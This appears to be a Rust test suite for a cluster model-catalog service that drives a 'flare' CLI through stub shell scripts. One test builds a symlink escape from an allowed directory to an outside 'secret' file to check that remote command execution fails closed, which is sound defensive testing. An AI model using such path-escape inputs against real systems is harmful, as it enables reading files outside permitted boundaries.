
    // Large `.cache/huggingface/download/` metadata tree (thousands of files) must not cause
    // `scan_truncated` when shards are complete, while `.incomplete` markers are still detected.
    let cache_dir = root.join("cache-noisy");
    let dl_cache = cache_dir.join(".cache/huggingface/download");
    fs::create_dir_all(&dl_cache).unwrap();
    fs::write(cache_dir.join("model.safetensors"), vec![3u8; 512]).unwrap();
    for i in 0..20_000 {
        fs::write(dl_cache.join(format!("{i:05}.lock")), b"").unwrap();
    }
    let fp_cache = compute_dir_fingerprint(&cache_dir);
    assert!(
        !fp_cache.scan_truncated,
        "cache metadata noise must not trigger scan truncation"
    );
    assert!(
        !fp_cache.incomplete,
        "cache metadata noise must not mark a complete core incomplete: {:?}",
        fp_cache.incomplete_reasons
    );
    assert!(fp_cache.fingerprint.is_some());

    fs::write(dl_cache.join("shard.incomplete"), b"half").unwrap();
    let fp_cache_partial = compute_dir_fingerprint(&cache_dir);
    assert!(fp_cache_partial.incomplete);
    assert!(
        fp_cache_partial
            .incomplete_reasons
            .iter()
            .any(|r| r.contains("partial/incomplete"))
    );

    // Nested `hf download --local-dir` metadata lives below a/b under the cache and must not
    // trip the repository-relative depth budget.
    let nested_dir = root.join("cache-nested");
    let nested_meta = nested_dir.join(".cache/huggingface/download/a/b");
    fs::create_dir_all(&nested_meta).unwrap();
    fs::create_dir_all(nested_dir.join("a/b")).unwrap();
    fs::write(nested_dir.join("a/b/model.safetensors"), vec![4u8; 512]).unwrap();
    fs::write(
        nested_meta.join("model.safetensors.metadata"),
        "1111111111111111111111111111111111111111\netag\n1712345678.0\n",
    )
    .unwrap();
    let fp_nested = compute_dir_fingerprint(&nested_dir);
    assert!(
        !fp_nested.scan_truncated,
        "nested cache metadata must not truncate the scan"
    );
    assert!(
        fp_nested.fingerprint.is_some(),
        "nested core must retain its fingerprint"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn classify_local_dir_marks_lone_safetensors_cold_dirs_unknown_without_promotable_path() {
    let root = std::env::temp_dir().join(format!(
        "chaldea-classify-{}-{}",
        std::process::id(),
        now_millis()
    ));
    let _ = fs::remove_dir_all(&root);
    let steering = root.join("steering-lora");
    fs::create_dir_all(&steering).unwrap();
    fs::write(steering.join("lora.safetensors"), vec![0u8; 12_288]).unwrap();
    let entry = LocalModelDir {
        dir_name: "steering-lora".into(),
        path: steering.clone(),
        bytes: 12_288,
        repository: None,
        revision: None,
        source: None,
    };
    let (kind, promotable) = super::inventory::classify_local_dir(&entry, false);
    assert_eq!(kind, "unknown");
    assert!(promotable.is_none());

    // A genuine FLARE core directory (with deployments/ or publisher.json) still promotes.
    let flare_marker = root.join("my-flare-core");
    fs::create_dir_all(flare_marker.join("deployments")).unwrap();
    fs::write(flare_marker.join("model.safetensors"), vec![0u8; 128]).unwrap();
    let entry_marker = LocalModelDir {
        dir_name: "my-flare-core".into(),
        path: flare_marker,
        bytes: 128,
        repository: None,
        revision: None,
        source: None,
    };
    let (kind_marker, promotable_marker) =
        super::inventory::classify_local_dir(&entry_marker, false);
    assert_eq!(kind_marker, "flare_core");
    assert!(
        promotable_marker
            .as_deref()
            .is_some_and(|p| p.ends_with("model.safetensors"))
    );
    let _ = fs::remove_dir_all(&root);
}

#[tokio::test]
async fn inventory_mismatch_details_include_parent_model_and_per_node_sizes() {
    let dir = std::env::temp_dir().join(format!(
        "chaldea-mismatch-human-{}-{}",
        std::process::id(),
        now_millis()
    ));
    let _ = fs::remove_dir_all(&dir);
    let local_cores = dir.join("cores");
    let deployment = local_cores.join("drift-model").join("deployments/hash123");
    fs::create_dir_all(&deployment).unwrap();
    fs::write(deployment.join("graphs.safetensors"), vec![0u8; 64]).unwrap();

    let fake_bin = dir.join("fake-flare");
    let script = r#"#!/bin/sh
if [ "$1" = "orbit" ] && [ "$2" = "cores" ]; then
  cat <<'EOF'
{
  "cluster": "sparks",
  "nodes": [
    {"name": "spark-0", "reachable": true, "cores": [
      {"name": "drift-core", "files": [{"name": "deployments/hash123/rank-0/graphs.safetensors", "size": 432000000}], "verified": true, "bytes": 432000000}
    ]},
    {"name": "spark-1", "reachable": true, "cores": [
      {"name": "drift-core", "files": [{"name": "deployments/hash123/rank-1/graphs.safetensors", "size": 417000000}], "verified": true, "bytes": 417000000}
    ]}
  ]
}
EOF
  exit 0
fi
if [ "$1" = "orbit" ] && [ "$2" = "ls" ]; then
  echo '{"cluster":"sparks","saved":[],"nodes":[]}'
  exit 0
fi
exit 1
"#;
    fs::write(&fake_bin, script).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).unwrap();
    }
    let mut keys = crate::keys::Keys::open(&dir).unwrap();
    let _ = keys.create("ops").unwrap();
    let mut cfg = crate::config::Config {
        flare: fake_bin,
        ..crate::config::Config::default()
    };
    cfg.catalog.cores_dir = Some(local_cores);
    cfg.catalog.models_dir = dir.join("cold");
    fs::create_dir_all(cfg.catalog.models_dir.clone()).unwrap();
    let app = Arc::new(App::new(
        cfg.clone(),
        crate::flare::Flare::cli(cfg.flare.clone(), Some("sparks".into()), Vec::new()),
        Arc::new(Store::new()),
        keys,
        None,
        dir.join("state"),
    ));
    let inv = get_storage_inventory(&app).await;
    let mm = &inv["diagnostics"]["cross_node_mismatches"][0];
    assert_eq!(mm["parent_model"], "drift-model", "{mm}");
    let reasons = mm["reasons"].as_array().unwrap();
    let size_reason = reasons
        .iter()
        .find(|r| {
            r.as_str()
                .is_some_and(|s| s.contains("cached byte size differs"))
        })
        .expect("byte size mismatch reason");
    let text = size_reason.as_str().unwrap();
    assert!(text.contains("for drift-model"), "{text}");
    assert!(text.contains("spark-0: 412.0 MiB (432000000 B)"), "{text}");
    assert!(text.contains("spark-1: 397.7 MiB (417000000 B)"), "{text}");
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn remote_flare_cmdline_enforces_realpath_containment_before_exec() {
    use std::os::unix::fs::PermissionsExt;

    let dir = std::env::temp_dir().join(format!(
        "chaldea-remote-realpath-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let _ = fs::remove_dir_all(&dir);
    let bin_dir = dir.join("bin");
    let root_dir = dir.join("cores");
    let outside_dir = dir.join("outside");
    fs::create_dir_all(&bin_dir).unwrap();
    fs::create_dir_all(&root_dir).unwrap();
    fs::create_dir_all(&outside_dir).unwrap();

    let inside_file = root_dir.join("good.safetensors");
    fs::write(&inside_file, b"ok").unwrap();
    let outside_file = outside_dir.join("secret.safetensors");
    fs::write(&outside_file, b"secret").unwrap();
    let escape_link = root_dir.join("escape.safetensors");
    std::os::unix::fs::symlink(&outside_file, &escape_link).unwrap();

    let flare_called = dir.join("flare.called");
    let stub_flare = bin_dir.join("flare");
    fs::write(
        &stub_flare,
        format!(
            "#!/bin/sh\necho \"$@\" > \"{}\"\necho '{{\"ok\":true}}'\n",
            flare_called.display()
        ),
    )
    .unwrap();
    fs::set_permissions(&stub_flare, fs::Permissions::from_mode(0o755)).unwrap();

    let roots = vec![root_dir.clone()];

    // 1. Symlink inside allowed root pointing outside MUST fail closed before exec'ing `flare`.
    let args_escape = vec![
        "inspect".to_owned(),
        escape_link.display().to_string(),
        "--frontend".to_owned(),
        "--json".to_owned(),
    ];
    let cmd_escape = build_remote_flare_cmdline_with_containment(
        &args_escape,
        Some(&escape_link.display().to_string()),
        &roots,
    );
    assert!(cmd_escape.contains("realpath -e --"));
    let (script_part, _) = cmd_escape.split_once(" _ ").unwrap();
    assert!(!script_part.contains(&escape_link.display().to_string()));
    assert!(
        script_part.find("realpath -e --").unwrap() < script_part.find("exec \"$BIN\"").unwrap()
    );

    let out_escape = std::process::Command::new("sh")
        .args(["-c", &cmd_escape])
        .env("HOME", &dir)
        .env("PATH", format!("{}:/usr/bin:/bin", bin_dir.display()))
        .output()
        .unwrap();
    assert_eq!(
        out_escape.status.code(),
        Some(40),
        "expected exit 40 on symlink escape, stderr: {}",
        String::from_utf8_lossy(&out_escape.stderr)
    );
    assert!(
        !flare_called.exists(),
        "flare binary must NOT be executed when remote symlink escapes allowed root"
    );

    // 2. Contained real file passes `realpath -e --` check and executes `flare`.
    let args_ok = vec![
        "plan".to_owned(),
        inside_file.display().to_string(),
        "--offline".to_owned(),
        "--json".to_owned(),
    ];
    let cmd_ok = build_remote_flare_cmdline_with_containment(
        &args_ok,
        Some(&inside_file.display().to_string()),
        &roots,
    );
    let out_ok = std::process::Command::new("sh")
        .args(["-c", &cmd_ok])
        .env("HOME", &dir)
        .env("PATH", format!("{}:/usr/bin:/bin", bin_dir.display()))
        .output()
        .unwrap();
    assert!(
        out_ok.status.success(),
        "expected contained file to succeed, stderr: {}",
        String::from_utf8_lossy(&out_ok.stderr)
    );
    assert!(flare_called.exists());
    let _ = fs::remove_file(&flare_called);

    // 3. Repo reference (core_path = None) skips realpath check and executes `flare`.
    let args_repo = vec![
        "inspect".to_owned(),
        "nvidia/Qwen3.8@gb10".to_owned(),
        "--frontend".to_owned(),
        "--json".to_owned(),
    ];
    let cmd_repo = build_remote_flare_cmdline_with_containment(&args_repo, None, &roots);
    let out_repo = std::process::Command::new("sh")
        .args(["-c", &cmd_repo])
        .env("HOME", &dir)
        .env("PATH", format!("{}:/usr/bin:/bin", bin_dir.display()))
        .output()
        .unwrap();
    assert!(
        out_repo.status.success(),
        "expected repo ref to succeed, stderr: {}",
        String::from_utf8_lossy(&out_repo.stderr)
    );
    assert!(flare_called.exists());

    let _ = fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn describe_local_core_multi_deployment_fallback_passes_unverified_and_parses_deployment_ids()
{
    use std::os::unix::fs::PermissionsExt;

    let dir = std::env::temp_dir().join(format!(
        "chaldea-describe-unverified-{}-{}",
        std::process::id(),
        now_millis()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();

    let argv_log = dir.join("flare-argv.log");
    let fake_flare = dir.join("fake-flare-inspect.sh");
    // Mirrors upstream `ModelStore::inspect`: calling `flare inspect <CORE> --json` without
    // `--unverified` or `--deployment` fails with the same `--deployment` ambiguity error, whereas
    // `flare inspect <CORE> --unverified --json` emits the top-level `deployments[].id` array.
    fs::write(
        &fake_flare,
        format!(
            "#!/bin/sh\n\
             printf '%s\\n' \"$*\" >> '{}'\n\
             if [ \"$1\" != \"inspect\" ]; then exit 1; fi\n\
             shift 2\n\
             has_frontend=0\n\
             has_unverified=0\n\
             dep=\"\"\n\
             prev=\"\"\n\
             for a in \"$@\"; do\n\
               if [ \"$a\" = \"--frontend\" ]; then has_frontend=1\n\
               elif [ \"$a\" = \"--unverified\" ]; then has_unverified=1\n\
               elif [ \"$prev\" = \"--deployment\" ]; then dep=\"$a\"\n\
               fi\n\
               prev=\"$a\"\n\
             done\n\
             if [ \"$has_frontend\" = \"1\" ] && [ -z \"$dep\" ]; then\n\
               echo \"error: core has multiple deployments; pass --deployment <ID>\" >&2\n\
               exit 2\n\
             fi\n\
             if [ \"$has_frontend\" = \"0\" ] && [ -z \"$dep\" ]; then\n\
               if [ \"$has_unverified\" != \"1\" ]; then\n\
                 echo \"error: core has multiple deployments; pass --deployment <ID>\" >&2\n\
                 exit 2\n\
               fi\n\
               echo '{{\"deployments\":[{{\"id\":\"gb10-tp1-resident\",\"tensor_parallel\":1}},{{\"id\":\"gb10-tp1-pool\",\"tensor_parallel\":1}}]}}'\n\
               exit 0\n\
             fi\n\
             echo \"{{\\\"deployment\\\":\\\"$dep\\\",\\\"frontend\\\":{{\\\"reasoning\\\":{{\\\"parser\\\":\\\"qwen3\\\"}},\\\"reasoning_effort\\\":{{\\\"values\\\":[\\\"low\\\",\\\"high\\\"],\\\"default_value\\\":\\\"high\\\"}},\\\"speech\\\":null}}}}\"\n\
             exit 0\n",
            argv_log.display()
        ),
    )
    .unwrap();
    fs::set_permissions(&fake_flare, fs::Permissions::from_mode(0o755)).unwrap();

    let mut keys = crate::keys::Keys::open(&dir).unwrap();
    let _ = keys.create("ops").unwrap();
    let mut cfg = crate::config::Config {
        flare: fake_flare.clone(),
        ..crate::config::Config::default()
    };
    cfg.topology.nodes = vec![crate::sys::hostname_short()];
    let app = Arc::new(App::new(
        cfg,
        crate::flare::Flare::cli(fake_flare, None, Vec::new()),
        Arc::new(Store::new()),
        keys,
        None,
        dir.join("state"),
    ));

    let resp = describe_local_core(
        &app,
        CoreDescribeRequest {
            core: "acme/multi-core@unified".into(),
            node: None,
            deployment: None,
        },
    )
    .await
    .expect("multi-deployment fallback with --unverified should succeed");

    assert_eq!(resp.deployment.as_deref(), Some("gb10-tp1-resident"));
    assert_eq!(
        resp.deployments,
        vec!["gb10-tp1-resident".to_owned(), "gb10-tp1-pool".to_owned()]
    );
    assert_eq!(
        resp.reasoning_effort
            .as_ref()
            .and_then(|r| r.default_value.as_deref()),
        Some("high")
    );

    let logged = fs::read_to_string(&argv_log).unwrap();
    let calls: Vec<&str> = logged.lines().collect();
    assert_eq!(calls.len(), 3, "expected 3 flare inspect calls: {logged}");
    assert_eq!(
        calls[0],
        "inspect acme/multi-core@unified --frontend --json"
    );
    assert_eq!(
        calls[1],
        "inspect acme/multi-core@unified --unverified --json"
    );
    assert_eq!(
        calls[2],
        "inspect acme/multi-core@unified --frontend --json --deployment gb10-tp1-resident"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn detect_cluster_hardware_detail_separates_gpu_count_from_reachable_node_count() {
    let mk_gpu = |idx: u32, rev: &str| crate::flare::Gpu {
        index: idx,
        name: "NVIDIA GPU".into(),
        revision: rev.into(),
        memory_total: 128 << 30,
        memory_free: 120 << 30,
        utilization: Some(0),
        memory_utilization: Some(0),
        temperature: Some(40),
        clock_mhz: Some(2000),
        group: None,
        integrated: None,
    };

    // 1-node 4-GPU host: total gpus = 4, reachable_gpu_nodes = 1 (single-host!).
    let store_1x4 = Store::new();
    store_1x4.ingest(&crate::flare::Sample {
        cluster: "workstation".into(),
        at: 1000,
        nodes: vec![crate::flare::SampleNode {
            name: "spark-0".into(),
            reachable: true,
            error: None,
            gpus: (0..4).map(|i| mk_gpu(i, "gb202")).collect(),
            groups: vec![],
            agent: None,
        }],
    });
    let hw = detect_cluster_hardware_detail(&store_1x4);
    assert_eq!(hw.platform.as_deref(), Some("gb202"));
    assert_eq!(hw.gpus, 4);
    assert_eq!(hw.reachable_gpu_nodes, 1);

    // 2-node 2-GPU cluster: total gpus = 2, reachable_gpu_nodes = 2 (multi-host).
    let store_2x1 = Store::new();
    store_2x1.ingest(&crate::flare::Sample {
        cluster: "sparks".into(),
        at: 1000,
        nodes: vec![
            crate::flare::SampleNode {
                name: "spark-0".into(),
                reachable: true,
                error: None,
                gpus: vec![mk_gpu(0, "gb10")],
                groups: vec![],
                agent: None,
            },
            crate::flare::SampleNode {
                name: "spark-1".into(),
                reachable: true,
                error: None,
                gpus: vec![mk_gpu(0, "gb10")],
                groups: vec![],
                agent: None,
            },
        ],
    });
    let hw2 = detect_cluster_hardware_detail(&store_2x1);
    assert_eq!(hw2.platform.as_deref(), Some("gb10"));
    assert_eq!(hw2.gpus, 2);
    assert_eq!(hw2.reachable_gpu_nodes, 2);

    // Empty store: 0 GPUs, 0 reachable GPU nodes.
    let empty = Store::new();
    let hw0 = detect_cluster_hardware_detail(&empty);
    assert_eq!(hw0.platform, None);
    assert_eq!(hw0.gpus, 0);
    assert_eq!(hw0.reachable_gpu_nodes, 0);
}

#[test]
fn upstream_models_search_fixture_parses_cleanly() {
    let fixture = r#"{
        "query": "qwen",
        "platform": "gb10",
        "single_gpu_only": false,
        "tensor_parallel": 2,
        "topology": "multi-host",
        "filtered": true,
        "metadata": {"source": "hf", "fetched_at": 1795048030},
        "hidden": 3,
        "models": [
            {
                "id": "NVIDIA/Qwen3.8-Next-FLARE",
                "title": "Qwen3.8-Next",
                "publisher": "NVIDIA",
                "downloads": 42100,
                "likes": 215,
                "platforms": ["gb10"],
                "verified": true,
                "gated": false,
                "compatible": true
            }
        ]
    }"#;
    let parsed: UpstreamModelsSearchOutput = serde_json::from_str(fixture).unwrap();
    assert_eq!(parsed.query.as_deref(), Some("qwen"));
    assert_eq!(parsed.platform.as_deref(), Some("gb10"));
    assert_eq!(parsed.tensor_parallel, Some(2));
    assert_eq!(parsed.topology.as_deref(), Some("multi-host"));
    assert!(parsed.filtered);
    assert_eq!(parsed.models.len(), 1);
    assert_eq!(parsed.models[0].id, "NVIDIA/Qwen3.8-Next-FLARE");
    assert_eq!(parsed.models[0].extra["compatible"], json!(true));
}

#[tokio::test]
async fn search_flare_models_returns_gateway_timeout_and_bad_gateway_on_invalid_json() {
    use std::os::unix::fs::PermissionsExt;

    let dir = std::env::temp_dir().join(format!(
        "chaldea-search-errors-{}-{}",
        std::process::id(),
        crate::util::now_millis()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    let keys = crate::keys::Keys::open(&dir).unwrap();

    // 1. Timeout returns CatalogError::GatewayTimeout (mapped to HTTP 504).
    let slow_flare = dir.join("slow-flare.sh");
    fs::write(&slow_flare, "#!/bin/sh\nsleep 5\n").unwrap();
    fs::set_permissions(&slow_flare, fs::Permissions::from_mode(0o755)).unwrap();
    let app_slow = Arc::new(App::new(
        crate::config::Config::default(),
        crate::flare::Flare::cli(slow_flare, None, vec![]),
        Arc::new(Store::new()),
        keys,
        None,
        dir.join("state"),
    ));
    let err = search_flare_models_with_timeout(
        &app_slow,
        Some("qwen"),
        None,
        None,
        None,
        false,
        Duration::from_millis(100),
    )
    .await
    .expect_err("slow search must time out");
    assert!(
        matches!(err, CatalogError::GatewayTimeout(_)),
        "expected GatewayTimeout, got {err:?}"
    );

    // 2. Corrupt JSON output returns CatalogError::BadGateway (mapped to HTTP 502, never supported=false).
    let bad_json_flare = dir.join("bad-json-flare.sh");
    fs::write(&bad_json_flare, "#!/bin/sh\necho 'not-valid-json'\n").unwrap();
    fs::set_permissions(&bad_json_flare, fs::Permissions::from_mode(0o755)).unwrap();
    let keys2 = crate::keys::Keys::open(&dir).unwrap();
    let app_bad = Arc::new(App::new(
        crate::config::Config::default(),
        crate::flare::Flare::cli(bad_json_flare, None, vec![]),
        Arc::new(Store::new()),
        keys2,
        None,
        dir.join("state2"),
    ));
    let err2 = search_flare_models(&app_bad, Some("qwen"), None, None, None, false)
        .await
        .expect_err("corrupt JSON must return BadGateway");
    assert!(
        matches!(err2, CatalogError::BadGateway(_)),
        "expected BadGateway, got {err2:?}"
    );

    // 3. clap exit code 2 for an invalid `--platform` value maps to BadRequest (HTTP 400).
    let bad_plat_flare = dir.join("bad-plat-flare.sh");
    fs::write(
        &bad_plat_flare,
        "#!/bin/sh\necho \"error: invalid value 'bogus' for '--platform <PLATFORM>'\" >&2\nexit 2\n",
    )
    .unwrap();
    fs::set_permissions(&bad_plat_flare, fs::Permissions::from_mode(0o755)).unwrap();
    let keys3 = crate::keys::Keys::open(&dir).unwrap();
    let app_bad_plat = Arc::new(App::new(
        crate::config::Config::default(),
        crate::flare::Flare::cli(bad_plat_flare, None, vec![]),
        Arc::new(Store::new()),
        keys3,
        None,
        dir.join("state3"),
    ));
    let err3 = search_flare_models(
        &app_bad_plat,
        Some("qwen"),
        Some("bogus"),
        None,
        None,
        false,
    )
    .await
    .expect_err("invalid --platform exit 2 must return BadRequest");
    assert!(
        matches!(err3, CatalogError::BadRequest(_)),
        "expected BadRequest, got {err3:?}"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn classify_core_branch_recognizes_ad102_variants() {
    let ad1 = classify_core_branch("ad102").expect("ad102 branch must classify");
    assert_eq!(ad1.platform, "ad102");
    assert_eq!(ad1.tp_size, None);
    assert!(!ad1.archive);

    let ad2 = classify_core_branch("ad102-tp2").expect("ad102-tp2 branch must classify");
    assert_eq!(ad2.platform, "ad102");
    assert_eq!(ad2.tp_size, Some(2));
    assert!(!ad2.archive);
}

#[tokio::test]
async fn warm_core_cache_refreshes_local_status_verified_and_commit() {
    let dir = std::env::temp_dir().join(format!(
        "chaldea-core-cache-refresh-{}-{}",
        std::process::id(),
        crate::util::now_millis()
    ));
    let _ = fs::remove_dir_all(&dir);
    let cores_dir = dir.join("cores");
    fs::create_dir_all(&cores_dir).unwrap();
    let keys = crate::keys::Keys::open(&dir).unwrap();
    let mut cfg = crate::config::Config::default();
    cfg.catalog.cores_dir = Some(cores_dir.clone());
    let app = Arc::new(App::new(
        cfg,
        crate::flare::Flare::cli(PathBuf::from("/nonexistent/flare"), None, vec![]),
        Arc::new(Store::new()),
        keys,
        None,
        dir.join("state"),
    ));

    let dir_name = "test-core-gb10".to_owned();
    let remote_commit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".to_owned();
    let variant = CoreBranchVariant {
        revision: "gb10".into(),
        platform: "gb10".into(),
        tp_size: Some(1),
        archive: false,
        target_commit: remote_commit.clone(),
        matches_cluster: true,
        compat_note: None,
        total_bytes: None,
        file_count: None,
        has_engram: None,
        has_publisher_json: None,
        dir_name: dir_name.clone(),
        local_status: "not_downloaded",
        local_status_verified: false,
        local_commit: None,
        cached_on_nodes: Vec::new(),
        flare_command: String::new(),
        hf_command: String::new(),
    };
    *app.catalog.core_cache.lock().await = Some(CachedCoreCatalog {
        at: Instant::now(),
        fetched_at: crate::util::now_millis(),
        sources: Vec::new(),
        repos: vec![CoreRepoEntry {
            repository: "org/test-core".into(),
            source_name: "test".into(),
            requested_revision: None,
            base_model: None,
            license: None,
            last_modified: None,
            likes: 1,
            gated: false,
            tags: Vec::new(),
            modality: None,
            platforms: vec!["gb10".into()],
            variants: vec![variant],
        }],
    });

    // Write a downloaded directory with matching sidecar commit AFTER the cache was populated.
    let variant_dir = cores_dir.join(&dir_name);
    fs::create_dir_all(&variant_dir).unwrap();
    let sidecar = DownloadSidecar {
        repository: "org/test-core".into(),
        revision: "gb10".into(),
        commit: Some(remote_commit.clone()),
        downloaded_at: crate::util::now_millis(),
        source: Some("hf".into()),
    };
    fs::write(
        variant_dir.join(SIDECAR_FILE),
        serde_json::to_vec(&sidecar).unwrap(),
    )
    .unwrap();

    let resp = get_core_catalog(&app, false).await;
    let v = &resp.repos[0].variants[0];
    assert_eq!(v.local_status, "up_to_date");
    assert!(
        v.local_status_verified,
        "warm cache hit must update local_status_verified"
    );
    assert_eq!(
        v.local_commit.as_deref(),
        Some(remote_commit.as_str()),
        "warm cache hit must update local_commit"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn describe_local_core_parses_captured_draft_depths_and_handles_absent_speculation() {
    use std::os::unix::fs::PermissionsExt;

    let dir = std::env::temp_dir().join(format!(
        "chaldea-describe-mtp-depths-{}-{}",
        std::process::id(),
        now_millis()
    ));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();

    let payload_file = dir.join("inspect-out.json");
    let argv_log = dir.join("flare-argv.log");
    let fake_flare = dir.join("fake-flare-mtp.sh");
    fs::write(
        &fake_flare,
        format!(
            "#!/bin/sh\n\
             printf '%s\\n' \"$*\" >> '{}'\n\
             cat '{}'\n\
             exit 0\n",
            argv_log.display(),
            payload_file.display(),
        ),
    )
    .unwrap();
    fs::set_permissions(&fake_flare, fs::Permissions::from_mode(0o755)).unwrap();

    let mut keys = crate::keys::Keys::open(&dir).unwrap();
    let _ = keys.create("ops").unwrap();
    let mut cfg = crate::config::Config {
        flare: fake_flare.clone(),
        ..crate::config::Config::default()
    };
    cfg.topology.nodes = vec![crate::sys::hostname_short()];
    let app = Arc::new(App::new(
        cfg,
        crate::flare::Flare::cli(fake_flare, None, Vec::new()),
        Arc::new(Store::new()),
        keys,
        None,
        dir.join("state"),
    ));

    // 1. Populated `speculation.captured_draft_depths` (including malformed entries ignored cleanly).
    let with_depths = json!({
        "deployment": "gb10-tp1",
        "frontend": {
            "reasoning": null,
            "speech": null
        },
        "speculation": {
            "widths": [4, 8],
            "fixed_width": false,
            "token_capacity": 8,
            "captured_draft_depths": [
                { "draft_tokens": 7, "batch_capacities": [1, 2] },
                { "draft_tokens": 3, "batch_capacities": [4, 8, 16, 8] },
                { "draft_tokens": 0, "batch_capacities": [1] },
                { "draft_tokens": "bad" },
                { "draft_tokens": 1 }
            ]
        }
    });
    fs::write(&payload_file, serde_json::to_string(&with_depths).unwrap()).unwrap();

    let resp = describe_local_core(
        &app,
        CoreDescribeRequest {
            core: "acme/mtp-core@gb10".into(),
            node: None,
            deployment: None,
        },
    )
    .await
    .expect("describe_local_core should succeed");

    assert_eq!(
        resp.captured_draft_depths,
        vec![
            CapturedDraftDepthSpec {
                draft_tokens: 1,
                batch_capacities: vec![],
            },
            CapturedDraftDepthSpec {
                draft_tokens: 3,
                batch_capacities: vec![4, 8, 16],
            },
            CapturedDraftDepthSpec {
                draft_tokens: 7,
                batch_capacities: vec![1, 2],
            },
        ]
    );
    // Single `flare inspect` call (no extra subprocess invocations).
    let logged = fs::read_to_string(&argv_log).unwrap();
    assert_eq!(logged.lines().count(), 1, "expected 1 call: {logged}");

    // JSON round-trip preserves `captured_draft_depths`.
    let serialized = serde_json::to_string(&resp).unwrap();
    let roundtrip: CoreDescribeResponse = serde_json::from_str(&serialized).unwrap();
    assert_eq!(roundtrip.captured_draft_depths, resp.captured_draft_depths);

    // 2. Missing `speculation` omits `captured_draft_depths` on serialization.
    let without_spec = json!({
        "deployment": "gb10-tp1",
        "frontend": { "reasoning": null, "speech": null }
    });
    fs::write(&payload_file, serde_json::to_string(&without_spec).unwrap()).unwrap();

    let resp_empty = describe_local_core(
        &app,
        CoreDescribeRequest {
            core: "acme/plain-core@gb10".into(),
            node: None,
            deployment: None,
        },
    )
    .await
    .expect("describe_local_core without speculation should succeed");
    assert!(resp_empty.captured_draft_depths.is_empty());
    let serialized_empty = serde_json::to_value(&resp_empty).unwrap();
    assert!(
        serialized_empty.get("captured_draft_depths").is_none(),
        "empty captured_draft_depths must be skipped in JSON: {serialized_empty}"
    );

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn parse_captured_draft_depths_falls_back_on_top_level_null_and_merges_duplicates() {
    let raw = json!({
        "speculation": {
            "captured_draft_depths": null
        },
        "frontend": {
            "speculation": {
                "captured_draft_depths": [
                    { "draft_tokens": 5, "batch_capacities": [8, 2] },
                    { "draft_tokens": 3, "batch_capacities": [16, 4] },
                    { "draft_tokens": 5, "batch_capacities": [4, 2, 0] },
                    { "draft_tokens": 3, "batch_capacities": [1, 4] }
                ]
            }
        }
    });
    let frontend = raw.get("frontend").unwrap();
    let parsed = parse_captured_draft_depths(&raw, frontend);
    assert_eq!(
        parsed,
        vec![
            CapturedDraftDepthSpec {
                draft_tokens: 3,
                batch_capacities: vec![1, 4, 16],
            },
            CapturedDraftDepthSpec {
                draft_tokens: 5,
                batch_capacities: vec![2, 4, 8],
            },
        ]
    );

    // Top-level `speculation: null` also falls back cleanly to `frontend.speculation`.
    let raw_null_spec = json!({
        "speculation": null,
        "frontend": {
            "speculation": {
                "captured_draft_depths": [
                    { "draft_tokens": 2, "batch_capacities": [4, 1] }
                ]
            }
        }
    });
    let parsed2 =
        parse_captured_draft_depths(&raw_null_spec, raw_null_spec.get("frontend").unwrap());
    assert_eq!(
        parsed2,
        vec![CapturedDraftDepthSpec {
            draft_tokens: 2,
            batch_capacities: vec![1, 4],
        }]
    );
}
